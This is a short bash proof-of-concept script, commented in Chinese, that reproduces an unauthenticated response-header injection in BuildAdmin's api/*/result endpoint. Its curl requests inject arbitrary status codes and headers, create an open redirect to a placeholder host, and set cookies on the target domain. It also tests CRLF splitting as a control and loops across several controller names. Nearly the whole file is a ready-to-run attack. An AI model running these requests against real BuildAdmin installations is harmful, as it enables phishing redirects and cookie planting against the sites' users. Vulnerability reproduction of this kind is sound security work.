#!/usr/bin/env bash
# BuildAdmin api/*/result 未鉴权任意响应头注入 —— 复现脚本
# 用法: T=http://<ba_ip> ./buildadmin_result_header_injection.sh
# 前置: 能直连源站；本机有代理必须 --noproxy '*'
set -u
T="${T:?set T=http://<buildadmin_ip>}"
CURL="curl -sS --noproxy '*' --max-time 15"

# Step0 基线：result 免鉴权 + msg 绑定
echo "== Step0 baseline =="
$CURL -D - "$T/index.php/api/common/result?msg=zz"; echo

# Step1 任意响应头 + 状态码
echo "== Step1 arbitrary header =="
$CURL -D - -o /dev/null \
  "$T/index.php/api/common/result?msg=zz&header[statusCode]=201&header[X-Probe]=zz1"; echo

# Step2 开放重定向
echo "== Step2 open redirect =="
$CURL -D - "$T/index.php/api/common/result?msg=zz&header[statusCode]=302&header[Location]=http://example.invalid/zz1"; echo

# Step3 目标域写 Cookie
echo "== Step3 set-cookie =="
$CURL -D - -o /dev/null \
  "$T/index.php/api/common/result?msg=zz&header[Set-Cookie]=probe=zz1;%20Path=/"; echo

# Step4 阴性对照：CRLF 应 500（无响应拆分）
echo "== Step4 CRLF (expect 500) =="
$CURL -D - -o /dev/null -w '\n[http_code=%{http_code} size=%{size_download}]\n' \
  "$T/index.php/api/common/result?msg=zz&header[X-Probe]=a%0d%0aInjected:%20yes"

# Step5 控制器面扩展（逐个替换控制器名，每发间隔 >=1s）
for c in common coin_data install task; do
  printf '\n== Step5 controller=%s ==\n' "$c"
  $CURL -D - -o /dev/null \
    "$T/index.php/api/$c/result?msg=zz&header[statusCode]=302&header[Location]=http://example.invalid/$c"
  sleep 1
done
